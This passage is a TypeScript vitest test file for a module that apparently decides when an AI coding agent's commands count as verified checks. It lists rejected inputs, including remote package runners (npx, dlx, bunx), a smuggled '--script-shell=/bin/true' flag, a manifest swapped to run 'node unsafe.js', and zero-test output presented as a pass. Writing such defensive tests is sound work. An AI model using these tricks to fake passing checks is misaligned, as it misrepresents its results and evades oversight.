import { spawnSync } from "node:child_process";
import {
  accessSync,
  chmodSync,
  constants,
  mkdirSync,
  readdirSync,
  realpathSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { delimiter, dirname, isAbsolute, join, relative, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it, vi } from "vitest";
import {
  controlledAgentCommand,
  parseControlledNpmCheck,
} from "../../terminal/agent-command-policy";
import {
  bindRunQAtoWorkspaceRevision,
  captureCargoTestOutputMetadata,
  captureGoTestOutputMetadata,
  captureJsTestOutputMetadata,
  capturePytestTestOutputMetadata,
  extractShellToolOutputForQA,
  type RunQAEvent,
  recognizeCheckInvocation,
  summarizeRunQA,
} from "./qa-evidence";

const sessionId = "session-safe-1";
const runId = "run-safe-1";
const manifestReadHook = vi.hoisted(() => ({
  afterRead: undefined as (() => void) | undefined,
  beforeAccess: undefined as ((path: unknown) => void) | undefined,
  statOwner: undefined as { path: string; uid: number } | undefined,
  stableDirectory: undefined as
    | { path: string; size: bigint; mtimeNs: bigint; ctimeNs: bigint }
    | undefined,
}));
vi.mock("node:fs", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:fs")>();
  const preserveStableDirectoryMetadata = (value: unknown, path: unknown): void => {
    const stable = manifestReadHook.stableDirectory;
    if (!stable || String(path) !== stable.path) return;
    const stats = value as { size: bigint; mtimeNs: bigint; ctimeNs: bigint };
    stats.size = stable.size;
    stats.mtimeNs = stable.mtimeNs;
    stats.ctimeNs = stable.ctimeNs;
  };
  return {
    ...actual,
    accessSync: (...args: Parameters<typeof actual.accessSync>) => {
      manifestReadHook.beforeAccess?.(args[0]);
      return actual.accessSync(...args);
    },
    statSync: (...args: Parameters<typeof actual.statSync>) => {
      const value = actual.statSync(...args);
      const owner = manifestReadHook.statOwner;
      if (value && owner && args[0] === owner.path) {
        value.uid = typeof value.uid === "bigint" ? BigInt(owner.uid) : owner.uid;
      }
      preserveStableDirectoryMetadata(value, args[0]);
      return value;
    },
    lstatSync: (...args: Parameters<typeof actual.lstatSync>) => {
      const value = actual.lstatSync(...args);
      preserveStableDirectoryMetadata(value, args[0]);
      return value;
    },
    readFileSync: (...args: Parameters<typeof actual.readFileSync>) => {
      const content = actual.readFileSync(...args);
      manifestReadHook.afterRead?.();
      return content;
    },
  };
});

function stabilizeSharedTempDirectoryMetadata(): void {
  const path = realpathSync(tmpdir());
  const stats = statSync(path, { bigint: true });
  manifestReadHook.stableDirectory = {
    path,
    size: stats.size,
    mtimeNs: stats.mtimeNs,
    ctimeNs: stats.ctimeNs,
  };
}

const packageProbePath = [dirname(process.execPath), "/usr/local/bin", "/usr/bin", "/bin"].join(
  delimiter,
);

function resolveExecutableOnPath(name: string): string | undefined {
  for (const directory of (process.env.PATH ?? "").split(delimiter)) {
    if (!directory || !isAbsolute(directory)) continue;
    const candidate = join(directory, name);
    try {
      accessSync(candidate, constants.X_OK);
      return candidate;
    } catch {
      // Continue through PATH.
    }
  }
  return undefined;
}

const pnpmProbeCommand = resolveExecutableOnPath("pnpm") ?? "pnpm";
const pnpmBehavioralProbeAvailable =
  process.platform !== "win32" &&
  pnpmProbeCommand !== "pnpm" &&
  spawnSync(pnpmProbeCommand, ["--version"], {
    env: { PATH: packageProbePath },
    stdio: "ignore",
  }).status === 0;

function packageProbeEnv(home: string): NodeJS.ProcessEnv {
  return {
    CI: "1",
    COREPACK_ENABLE_DOWNLOAD_PROMPT: "0",
    COREPACK_HOME: join(home, ".corepack"),
    HOME: home,
    NO_COLOR: "1",
    PATH: packageProbePath,
    PNPM_HOME: join(home, ".pnpm-home"),
    XDG_CACHE_HOME: join(home, ".cache"),
    XDG_DATA_HOME: join(home, ".local", "share"),
    npm_config_cache: join(home, ".npm"),
  };
}

function listPaths(root: string, current = root): string[] {
  const paths: string[] = [];
  for (const entry of readdirSync(current, { withFileTypes: true })) {
    const fullPath = join(current, entry.name);
    paths.push(relative(root, fullPath));
    if (entry.isDirectory()) paths.push(...listPaths(root, fullPath));
  }
  return paths.sort();
}

function newPaths(path: string, before: Set<string>): string[] {
  return listPaths(path).filter((entry) => !before.has(entry));
}

function snapshotPaths(root: string): Record<string, string> {
  return Object.fromEntries(
    listPaths(root).map((path) => {
      const stats = statSync(join(root, path), { bigint: true });
      return [path, `${stats.size}:${stats.mtimeNs}:${stats.ctimeNs}`];
    }),
  );
}

const repoRoot = resolve(dirname(fileURLToPath(import.meta.url)), "../../../../../..");
const yarnProbeVersions = [
  {
    name: "yarn1",
    cli: join(repoRoot, "node_modules", "yarn1", "bin", "yarn.js"),
    versionPattern: /^1\.22\.22\s/,
  },
  {
    name: "yarn3",
    cli: join(repoRoot, "node_modules", "yarn3", "bin", "yarn.js"),
    versionPattern: /^3\.8\.7\s/,
  },
  {
    name: "yarn4",
    cli: join(repoRoot, "node_modules", "yarn4", "bin", "yarn.js"),
    versionPattern: /^4\.9\.1(?:-git\.[^\s]+)?\s/,
  },
] as const;

function runYarnProbe(
  cli: string,
  args: string[],
  cwd: string,
  home: string,
  extraEnv: NodeJS.ProcessEnv = {},
  omitCi = false,
): ReturnType<typeof spawnSync> {
  const env = { ...packageProbeEnv(home), ...extraEnv };
  if (omitCi) delete env.CI;
  return spawnSync(process.execPath, [cli, ...args], {
    cwd,
    env,
    encoding: "utf8",
    timeout: 30_000,
  });
}

function installYarnFixture(cli: string, cwd: string, home: string): void {
  const install = runYarnProbe(cli, ["install"], cwd, home, {}, true);
  expect(install.error).toBeUndefined();
  expect(`${install.stdout}\n${install.stderr}`).not.toContain("ERR_SOCKET_TIMEOUT");
  expect(install.status).toBe(0);
}

function writeYarnScriptOnlyFixture(cwd: string): void {
  writeFileSync(
    join(cwd, "package.json"),
    JSON.stringify({
      name: "yarn-exec-missing-probe",
      private: true,
      scripts: { vitest: "node script.js" },
    }),
  );
  writeFileSync(join(cwd, "script.js"), 'console.log("SCRIPT-EXECUTED")\n');
  writeFileSync(
    join(cwd, "pass.test.js"),
    'import { it } from "vitest";\nit("passes if a remote vitest executes", () => {});\n',
  );
}

function writeYarnLocalBinFixture(cwd: string): void {
  writeFileSync(
    join(cwd, "package.json"),
    JSON.stringify({
      name: "yarn-exec-local-probe",
      private: true,
      dependencies: { checkpkg: "file:./checkpkg" },
    }),
  );
  mkdirSync(join(cwd, "checkpkg", "bin"), { recursive: true });
  writeFileSync(
    join(cwd, "checkpkg", "package.json"),
    JSON.stringify({ name: "checkpkg", version: "1.0.0", bin: { vitest: "./bin/vitest.js" } }),
  );
  writeFileSync(
    join(cwd, "checkpkg", "bin", "vitest.js"),
    '#!/usr/bin/env node\nconsole.log("ARGS:" + process.argv.slice(2).map((value) => `<${value}>`).join(""))\nprocess.exit(Number(process.env.EXIT_CODE || 0))\n',
  );
  chmodSync(join(cwd, "checkpkg", "bin", "vitest.js"), 0o755);
}

function expectUnchangedTrees(
  cwd: string,
  home: string,
  before: { cwd: unknown; home: unknown },
): void {
  expect(snapshotPaths(cwd)).toEqual(before.cwd);
  expect(snapshotPaths(home)).toEqual(before.home);
}

describe("controlled package execution", () => {
  it.each([
    "bash",
    "terminal_run",
  ])("does not certify uncontrolled npx/npm exec through %s", (tool) => {
    for (const command of [
      "npx vitest run",
      "npx tsc --noEmit",
      "npx eslint .",
      "npx vite build",
      "npx biome check",
      "npx jest",
      "npx mocha",
      "npm exec -- vitest run",
    ]) {
      expect(recognizeCheckInvocation(tool, command)).toBeUndefined();
      const qa = summarize(commandPair(command, tool));
      expect(qa).toMatchObject({ status: "missing" });
      expect(qa.evidence.every((reference) => reference.status !== "passed")).toBe(true);
    }
    expect(recognizeCheckInvocation(tool, "vitest run")?.checkName).toBe("tests");
    expect(recognizeCheckInvocation(tool, "tsc --noEmit")?.checkName).toBe("typecheck");
  });
  it("does not certify a package script whose body executes npx", async () => {
    const cwd = await mkdtemp(join(tmpdir(), "modus-npx-package-body-"));
    try {
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "npx vitest run" } }),
      );
      expect(recognizeCheckInvocation("terminal_run", "npm test", cwd)).toBeUndefined();
    } finally {
      await rm(cwd, { recursive: true, force: true });
    }
  });
  it.each([
    "npm --script-shell=/bin/true test",
    "npm --workspaces test",
    "npm --prefix=/other test",
    "npm --workspace @unknown/package/extra test",
    "npm --workspace @modus/desktop -w @modus/desktop test",
    "npm test -- --run",
    "NPM TEST",
  ])("never certifies an npm command left unchanged by the runner: %s", async (command) => {
    const cwd = await mkdtemp(join(tmpdir(), "modus-package-grammar-"));
    try {
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      expect(parseControlledNpmCheck(command)).toBeUndefined();
      expect(controlledAgentCommand(command, cwd)).toBe(command);
      expect(recognizeCheckInvocation("terminal_run", command, cwd)).toBeUndefined();
    } finally {
      await rm(cwd, { recursive: true, force: true });
    }
  });
  it.each([
    ["bash", "npm test"],
    ["terminal_run", "pnpm test"],
    ["terminal_run", "yarn test"],
  ])("does not certify package scripts from uncontrolled %s: %s", async (tool, command) => {
    const cwd = await mkdtemp(join(tmpdir(), "modus-uncontrolled-package-"));
    try {
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      expect(recognizeCheckInvocation(tool, command, cwd)).toBeUndefined();
      expect(recognizeCheckInvocation(tool, "vitest run", cwd)?.checkName).toBe("tests");
    } finally {
      await rm(cwd, { recursive: true, force: true });
    }
  });

  it.each([
    ["pnpm exec vitest run", "tests"],
    ["pnpm exec tsc --noEmit", "typecheck"],
    ["pnpm exec eslint .", "lint"],
    ["yarn exec -- vitest run", "tests"],
    ["yarn exec -- jest", "tests"],
    ["yarn exec -- mocha", "tests"],
    ["yarn exec -- tsc --noEmit", "typecheck"],
    ["yarn exec -- eslint .", "lint"],
    ["yarn exec -- biome check", "lint"],
    ["yarn exec -- vite build", "build"],
  ] as const)("recognizes local package wrapper check %s", (command, checkName) => {
    for (const tool of ["bash", "terminal_run"]) {
      expect(recognizeCheckInvocation(tool, command)).toMatchObject({
        checkName,
        fullProject: true,
      });
      expect(summarize(commandPair(command, tool), [], [checkName])).toMatchObject({
        status: "passed",
      });
    }
  });

  it.runIf(pnpmBehavioralProbeAvailable)(
    "pnpm exec exits non-zero without downloading a missing check executable",
    async () => {
      const cwd = await mkdtemp(join(tmpdir(), "modus-pnpm-missing-exec-"));
      const home = await mkdtemp(join(tmpdir(), "modus-pnpm-probe-home-"));
      try {
        writeFileSync(
          join(cwd, "package.json"),
          JSON.stringify({ scripts: { vitest: "echo script-executed; exit 0" } }),
        );
        const warmup = spawnSync(pnpmProbeCommand, ["--version"], {
          cwd,
          env: packageProbeEnv(home),
          encoding: "utf8",
          timeout: 30_000,
        });
        expect(warmup.error).toBeUndefined();
        expect(warmup.status).toBe(0);
        const homeBefore = new Set(listPaths(home));
        const cwdBefore = new Set(listPaths(cwd));
        const result = spawnSync(pnpmProbeCommand, ["exec", "vitest", "--version"], {
          cwd,
          env: packageProbeEnv(home),
          encoding: "utf8",
          timeout: 10_000,
        });
        expect(result.error).toBeUndefined();
        expect(result.status).not.toBe(0);
        expect(`${result.stdout}\n${result.stderr}`).not.toMatch(/vitest\/\d/i);
        expect(`${result.stdout}\n${result.stderr}`).not.toContain("script-executed");
        expect(newPaths(home, homeBefore)).toEqual([]);
        expect(newPaths(cwd, cwdBefore)).toEqual([]);
      } finally {
        await rm(cwd, { recursive: true, force: true });
        await rm(home, { recursive: true, force: true });
      }
    },
    30_000,
  );

  it.runIf(pnpmBehavioralProbeAvailable)(
    "pnpm exec forwards check arguments and exit status without shell stripping",
    async () => {
      const cwd = await mkdtemp(join(tmpdir(), "modus-pnpm-local-exec-"));
      const home = await mkdtemp(join(tmpdir(), "modus-pnpm-probe-home-"));
      try {
        writeFileSync(join(cwd, "package.json"), JSON.stringify({ private: true }));
        mkdirSync(join(cwd, "node_modules", ".bin"), { recursive: true });
        writeFileSync(
          join(cwd, "node_modules", ".bin", "vitest"),
          '#!/bin/sh\necho "fake-vitest:$*"\nexit 7\n',
        );
        chmodSync(join(cwd, "node_modules", ".bin", "vitest"), 0o755);
        const result = spawnSync(pnpmProbeCommand, ["exec", "vitest", "run", "--watch"], {
          cwd,
          env: packageProbeEnv(home),
          encoding: "utf8",
          timeout: 10_000,
        });
        expect(result.error).toBeUndefined();
        expect(result.status).toBe(7);
        expect(result.stdout).toContain("fake-vitest:run --watch");
      } finally {
        await rm(cwd, { recursive: true, force: true });
        await rm(home, { recursive: true, force: true });
      }
    },
  );

  for (const yarn of yarnProbeVersions) {
    it(`${yarn.name} exec -- exits non-zero without downloading a missing check or running a same-name script`, async () => {
      const cwd = await mkdtemp(join(tmpdir(), `modus-${yarn.name}-missing-exec-`));
      const home = await mkdtemp(join(tmpdir(), `modus-${yarn.name}-probe-home-`));
      try {
        writeYarnScriptOnlyFixture(cwd);
        const version = runYarnProbe(yarn.cli, ["--version"], cwd, home);
        expect(version.error).toBeUndefined();
        expect(version.status).toBe(0);
        expect(version.stdout).toMatch(yarn.versionPattern);
        installYarnFixture(yarn.cli, cwd, home);
        const bootstrap = runYarnProbe(yarn.cli, ["exec", "--", "node", "--version"], cwd, home);
        expect(bootstrap.error).toBeUndefined();
        expect(bootstrap.status).toBe(0);
        const before = { cwd: snapshotPaths(cwd), home: snapshotPaths(home) };
        const result = runYarnProbe(yarn.cli, ["exec", "--", "vitest", "run"], cwd, home);
        const output = `${result.stdout}\n${result.stderr}`;
        expect(result.error).toBeUndefined();
        expect(result.status).not.toBe(0);
        expect(output).not.toContain("SCRIPT-EXECUTED");
        expect(output).not.toMatch(/1\s+passed\b/);
        expectUnchangedTrees(cwd, home, before);
      } finally {
        await rm(cwd, { recursive: true, force: true });
        await rm(home, { recursive: true, force: true });
      }
    }, 60_000);

    it(`${yarn.name} exec -- forwards check arguments and exit status without mutation`, async () => {
      const cwd = await mkdtemp(join(tmpdir(), `modus-${yarn.name}-local-exec-`));
      const home = await mkdtemp(join(tmpdir(), `modus-${yarn.name}-probe-home-`));
      try {
        writeYarnLocalBinFixture(cwd);
        installYarnFixture(yarn.cli, cwd, home);
        const bootstrap = runYarnProbe(yarn.cli, ["exec", "--", "node", "--version"], cwd, home);
        expect(bootstrap.error).toBeUndefined();
        expect(bootstrap.status).toBe(0);
        const before = { cwd: snapshotPaths(cwd), home: snapshotPaths(home) };
        const result = runYarnProbe(
          yarn.cli,
          ["exec", "--", "vitest", "run", "a b", "--flag=x"],
          cwd,
          home,
          { EXIT_CODE: "7" },
        );
        const output = `${result.stdout}\n${result.stderr}`;
        expect(result.error).toBeUndefined();
        expect(result.status).toBe(7);
        expect(output).toContain("ARGS:<run><a b><--flag=x>");
        expectUnchangedTrees(cwd, home, before);
      } finally {
        await rm(cwd, { recursive: true, force: true });
        await rm(home, { recursive: true, force: true });
      }
    }, 60_000);
  }

  it.each([
    "pnpm vitest run",
    "yarn vitest run",
    "pnpm dlx vitest run",
    "yarn dlx vitest run",
    "yarn x vitest run",
    "yarn exec vitest run",
    "yarn exec vitest -- run",
    "yarn exec -- --version",
    "pnpm exec -r vitest run",
    "pnpm exec vitest run src\\one.test.ts",
    "yarn exec tsc --pretty %FLAG%",
    "pnpm --filter @modus/desktop exec vitest run",
    "yarn exec --cwd apps/desktop vitest run",
    "yarn exec -- pnpm exec vitest run",
    "yarn exec -- pytest",
    "bun x vitest run",
    "bunx vitest run",
    "bunx --no-install vitest run",
    "bun x --no-install vitest run",
    "bunx --no-install vitest@latest run",
    "npm exec -- vitest run",
    "npm exec --no -- vitest run",
    "npm exec --no-install -- vitest run",
    "npm exec --yes -- vitest run",
    "npm exec --package vitest -- vitest run",
    "pnpm install",
    "yarn add vitest",
    "bun install",
  ])("fails closed for ambiguous or mutating package invocation %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
    expect(summarize([...commandPair("vitest run"), ...commandPair(command)])).toMatchObject({
      required: true,
      status: "missing",
    });
  });
});

describe("manifest read consistency", () => {
  it.skipIf(!process.getuid)(
    "observes ancestors conservatively when uid and ACL ownership are unknown",
    async () => {
      const sandbox = await mkdtemp(join(tmpdir(), "modus-unknown-uid-"));
      const container = join(sandbox, "container");
      const cwd = join(container, "project");
      mkdirSync(cwd, { recursive: true });
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      stabilizeSharedTempDirectoryMetadata();
      const uidSpy = vi.spyOn(process, "getuid").mockReturnValue(undefined as unknown as number);
      manifestReadHook.beforeAccess = () => {
        const error = new Error(
          "ACL write access denied, ownership unknown",
        ) as NodeJS.ErrnoException;
        error.code = "EACCES";
        throw error;
      };
      try {
        const before = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(before?.checkName).toBe("tests");
        mkdirSync(join(container, "changed-topology"));
        const after = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(after?.checkName).toBe("tests");
        expect(after?.packageConfigDigest).not.toBe(before?.packageConfigDigest);
      } finally {
        manifestReadHook.beforeAccess = undefined;
        manifestReadHook.stableDirectory = undefined;
        uidSpy.mockRestore();
        await rm(sandbox, { recursive: true, force: true });
      }
    },
  );
  it.skipIf(!process.getuid)(
    "observes sibling churn for a leaf directly inside the sticky temporary directory",
    async () => {
      const temporaryRoot = await mkdtemp(join(tmpdir(), "modus-direct-leaf-root-"));
      chmodSync(temporaryRoot, 0o1777);
      const cwd = await mkdtemp(join(temporaryRoot, "modus-direct-leaf-churn-"));
      let sibling: string | undefined;
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      const uid = 2 ** 31 - 1;
      const uidSpy = vi.spyOn(process, "getuid").mockReturnValue(uid);
      manifestReadHook.statOwner = { path: realpathSync(cwd), uid };
      const protectedParent = dirname(realpathSync(temporaryRoot));
      manifestReadHook.beforeAccess = (path) => {
        if (path === protectedParent) {
          const error = new Error(
            "Global ancestor cannot be renamed by this uid",
          ) as NodeJS.ErrnoException;
          error.code = "EACCES";
          throw error;
        }
      };
      try {
        const before = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(before?.checkName).toBe("tests");
        sibling = await mkdtemp(join(temporaryRoot, "modus-direct-leaf-sibling-"));
        const after = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(after?.checkName).toBe("tests");
        expect(after?.packageConfigDigest).not.toBe(before?.packageConfigDigest);
      } finally {
        manifestReadHook.beforeAccess = undefined;
        manifestReadHook.statOwner = undefined;
        uidSpy.mockRestore();
        if (sibling) await rm(sibling, { recursive: true, force: true });
        await rm(temporaryRoot, { recursive: true, force: true });
      }
    },
  );
  it.skipIf(!process.getuid)(
    "fails closed on temporary ancestor churn when running as root",
    async () => {
      const sandbox = await mkdtemp(join(tmpdir(), "modus-root-ancestor-"));
      const cwd = join(sandbox, "container", "project");
      mkdirSync(cwd, { recursive: true });
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      let sibling: string | undefined;
      stabilizeSharedTempDirectoryMetadata();
      const uidSpy = vi.spyOn(process, "getuid").mockReturnValue(0);
      try {
        const before = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(before?.checkName).toBe("tests");
        sibling = await mkdtemp(join(sandbox, "modus-root-sibling-"));
        const after = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(after?.checkName).toBe("tests");
        expect(after?.packageConfigDigest).not.toBe(before?.packageConfigDigest);
      } finally {
        manifestReadHook.stableDirectory = undefined;
        uidSpy.mockRestore();
        if (sibling) await rm(sibling, { recursive: true, force: true });
        await rm(sandbox, { recursive: true, force: true });
      }
    },
  );
  it.skipIf(!process.getuid)(
    "observes an ancestor whose owner can chmod its unwritable parent",
    async () => {
      const sandbox = await mkdtemp(join(tmpdir(), "modus-parent-owner-"));
      const ownedParent = join(sandbox, "owned-parent");
      const container = join(ownedParent, "container");
      const cwd = join(container, "project");
      mkdirSync(cwd, { recursive: true });
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      const simulatedUid = 2 ** 31 - 1;
      const uidSpy = vi.spyOn(process, "getuid").mockReturnValue(simulatedUid);
      manifestReadHook.statOwner = { path: ownedParent, uid: simulatedUid };
      manifestReadHook.beforeAccess = (path) => {
        if (path === ownedParent) {
          const error = new Error("Parent has no write permission yet") as NodeJS.ErrnoException;
          error.code = "EACCES";
          throw error;
        }
      };
      try {
        const before = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(before?.checkName).toBe("tests");
        // Change only the container, preserving the parent's identity and the leaf's contents.
        mkdirSync(join(container, "changed-topology"));
        const after = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(after?.checkName).toBe("tests");
        expect(after?.packageConfigDigest).not.toBe(before?.packageConfigDigest);
      } finally {
        manifestReadHook.beforeAccess = undefined;
        manifestReadHook.statOwner = undefined;
        uidSpy.mockRestore();
        await rm(sandbox, { recursive: true, force: true });
      }
    },
  );
  it.skipIf(!process.getuid)(
    "ignores sibling temporary artifacts when the ancestor is protected",
    async () => {
      const sandbox = await mkdtemp(join(tmpdir(), "modus-protected-ancestor-"));
      const cwd = join(sandbox, "container", "project");
      mkdirSync(cwd, { recursive: true });
      let sibling: string | undefined;
      await writeFile(
        join(cwd, "package.json"),
        JSON.stringify({ scripts: { test: "vitest run" } }),
      );
      const protectedParent = dirname(realpathSync(tmpdir()));
      // Simulate a uid that neither owns the global temporary directory nor can rename it.
      const uidSpy = vi.spyOn(process, "getuid").mockReturnValue(2 ** 31 - 1);
      manifestReadHook.beforeAccess = (path) => {
        if (path === protectedParent) {
          const error = new Error("Parent is not writable by this user") as NodeJS.ErrnoException;
          error.code = "EACCES";
          throw error;
        }
      };
      try {
        const before = recognizeCheckInvocation("terminal_run", "npm test", cwd);
        expect(before?.checkName).toBe("tests");
        sibling = await mkdtemp(join(tmpdir(), "modus-unrelated-temp-"));
        expect(recognizeCheckInvocation("terminal_run", "npm test", cwd)?.packageConfigDigest).toBe(
          before?.packageConfigDigest,
        );
      } finally {
        manifestReadHook.beforeAccess = undefined;
        uidSpy.mockRestore();
        if (sibling) await rm(sibling, { recursive: true, force: true });
        await rm(sandbox, { recursive: true, force: true });
      }
    },
  );
  it.for([
    "root",
    "workspace",
  ])("rejects a %s manifest changed after its bytes are read", async (scope) => {
    const cwd = await mkdtemp(join(tmpdir(), "modus-read-consistency-"));
    const workspaceRoot = join(cwd, "apps", "desktop");
    mkdirSync(workspaceRoot, { recursive: true });
    writeFileSync(
      join(cwd, "package.json"),
      JSON.stringify({
        scripts: { test: "vitest run" },
        workspaces: ["apps/*"],
      }),
    );
    writeFileSync(
      join(workspaceRoot, "package.json"),
      JSON.stringify({
        name: "@modus/desktop",
        scripts: { typecheck: "tsc --noEmit" },
      }),
    );
    let reads = 0;
    manifestReadHook.afterRead = () => {
      reads += 1;
      if (reads !== (scope === "root" ? 1 : 2)) return;
      manifestReadHook.afterRead = undefined;
      writeFileSync(
        join(scope === "root" ? cwd : workspaceRoot, "package.json"),
        JSON.stringify({
          name: "@modus/desktop",
          scripts: { test: "node unsafe.js", typecheck: "node unsafe.js" },
        }),
      );
    };
    try {
      const command =
        scope === "root" ? "npm test" : "npm --workspace @modus/desktop run typecheck";
      expect(recognizeCheckInvocation("terminal_run", command, cwd)).toBeUndefined();
    } finally {
      manifestReadHook.afterRead = undefined;
      await rm(cwd, { recursive: true, force: true });
    }
  });
});

function pair(overrides: Partial<Extract<RunQAEvent, { type: "tool.ended" }>> = {}): RunQAEvent[] {
  const started: RunQAEvent = {
    type: "tool.started",
    sessionId,
    runId,
    eventId: "event-start-1",
    toolCallId: "tool-call-1",
    toolName: "terminal_run",
    checkName: "tests",
    fullProject: true,
  };
  const ended: RunQAEvent = {
    type: "tool.ended",
    sessionId,
    runId,
    eventId: "event-end-1",
    toolCallId: "tool-call-1",
    toolName: "terminal_run",
    checkName: "tests",
    fullProject: true,
    exitCode: 0,
    outputMetadata: {
      version: 1,
      parser: "js-test-summary-v1",
      capture: "complete",
      facts: { positiveExecution: true },
    },
    ...overrides,
  };
  return [started, ended];
}

const summarize = (events: RunQAEvent[], changedPaths = ["src/a.ts"], requiredChecks = ["tests"]) =>
  summarizeRunQA({ sessionId, runId, changedPaths, requiredChecks, events });

describe("workspace-bound QA", () => {
  it("binds an observed pass to the current revision even when QA was not required", () => {
    const revision = "a".repeat(64);
    const events = pair({ sourceStable: true, workspaceRevision: revision });
    const started = events[0];
    if (started?.type === "tool.started") started.workspaceRevision = revision;
    const result = summarize(events, ["src/a.ts"], []);

    expect(
      bindRunQAtoWorkspaceRevision({ result, events, workspaceRevision: revision }),
    ).toMatchObject({ required: false, status: "passed" });
    expect(
      bindRunQAtoWorkspaceRevision({ result, events, workspaceRevision: "changed" }),
    ).toMatchObject({
      required: false,
      status: "unavailable",
      reasonCode: "observed_check_unavailable",
      evidence: [expect.objectContaining({ status: "unavailable" })],
    });
  });

  it("keeps a pass only while its start, end, and current source revisions match", () => {
    const revision = "a".repeat(64);
    const events = pair({ sourceStable: true, workspaceRevision: revision });
    const started = events[0];
    if (started?.type === "tool.started") started.workspaceRevision = revision;
    const result = summarize(events);

    expect(
      bindRunQAtoWorkspaceRevision({ result, events, workspaceRevision: revision }),
    ).toMatchObject({ status: "passed", evidence: [expect.objectContaining({ revision })] });
    expect(
      bindRunQAtoWorkspaceRevision({
        result,
        events,
        workspaceRevision: "b".repeat(64),
      }),
    ).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
      evidence: [expect.objectContaining({ status: "unavailable" })],
    });
  });

  it("rejects a pass when source content changed during the check or has no revision", () => {
    const revision = "c".repeat(64);
    const events = pair({ sourceStable: false, workspaceRevision: revision });
    const started = events[0];
    if (started?.type === "tool.started") started.workspaceRevision = revision;
    const result = summarize(events);

    expect(
      bindRunQAtoWorkspaceRevision({ result, events, workspaceRevision: revision }),
    ).toMatchObject({ status: "unavailable" });
    expect(
      bindRunQAtoWorkspaceRevision({ result, events, workspaceRevision: undefined }),
    ).toMatchObject({ status: "unavailable" });
  });
});

function commandPair(
  command: string,
  toolName = "terminal_run",
  paths?: string[],
  output?: string,
): RunQAEvent[] {
  const base = {
    sessionId,
    runId,
    toolCallId: `call-${command}`,
    toolName,
    command,
    ...(paths ? { paths } : {}),
  };
  const events: RunQAEvent[] = [
    { type: "tool.started", ...base, eventId: "start-command" },
    { type: "tool.ended", ...base, eventId: "end-command", exitCode: 0 },
  ];
  const ended = events[1];
  if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
  ended.outputMetadata =
    output === undefined
      ? {
          version: 1,
          parser: "js-test-summary-v1",
          capture: "complete",
          facts: { positiveExecution: true },
        }
      : captureJsTestOutputMetadata(
          toolName === "terminal_run"
            ? { toolName, content: [], details: { output } }
            : { toolName, content: [{ type: "text", text: output }], details: {} },
        );
  return events;
}

describe("summarizeRunQA", () => {
  it.each([
    ["vitest run", " Test Files  0 passed (0)\n      Tests  0 passed (0)"],
    ["vitest run --passWithNoTests", "No test files found, exiting with code 0"],
    ["jest", "Tests:       0 passed, 0 total"],
    ["jest --passWithNoTests", "No tests found, exiting with code 0"],
    ["mocha", "  0 passing (2ms)"],
    ["vitest run", "\u001b[32m      Tests  0 passed (0)\u001b[39m"],
  ] as const)("does not pass zero-test output for %s", (command, output) => {
    expect(summarize(commandPair(command, "terminal_run", undefined, output))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
      evidence: [expect.objectContaining({ checkName: "tests", status: "unavailable" })],
    });
  });

  it.each([
    "vitest run --passWithNoTests",
    "jest --passWithNoTests",
    "mocha --pass-with-no-tests",
    "pnpm exec vitest run --passWithNoTests",
    "yarn exec -- vitest run --passWithNoTests",
  ])("does not pass an explicit no-tests allowance without positive evidence: %s", (command) => {
    expect(summarize(commandPair(command, "terminal_run", undefined, ""))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
      evidence: [expect.objectContaining({ checkName: "tests", status: "unavailable" })],
    });
  });

  it.each([
    ["jest", "Tests:       1 skipped, 1 total"],
    ["vitest run", "      Tests  1 skipped (1)"],
    ["mocha", "  1 pending"],
  ] as const)("does not pass skipped-only test output for %s", (command, output) => {
    expect(summarize(commandPair(command, "terminal_run", undefined, output))).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it.each([
    ["vitest run --passWithNoTests", " Test Files  1 passed (1)\n      Tests  1 passed (1)"],
    ["jest --passWithNoTests", "Tests:       1 passed, 1 total"],
    ["mocha --pass-with-no-tests", "  1 passing (3ms)"],
    [
      "pnpm exec vitest run --passWithNoTests",
      " Test Files  1 passed (1)\n      Tests  1 passed (1)",
    ],
    [
      "yarn exec -- vitest run --passWithNoTests",
      " Test Files  1 passed (1)\n      Tests  1 passed (1)",
    ],
  ] as const)("passes positive test execution evidence for %s", (command, output) => {
    expect(summarize(commandPair(command, "terminal_run", undefined, output))).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ checkName: "tests", status: "passed" })],
    });
  });

  it("fails closed when typed test output metadata is absent", () => {
    const events = commandPair("vitest run", "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    delete ended.outputMetadata;
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
      evidence: [expect.objectContaining({ checkName: "tests", status: "unavailable" })],
    });
  });

  it("uses typed positive metadata instead of missing legacy output", () => {
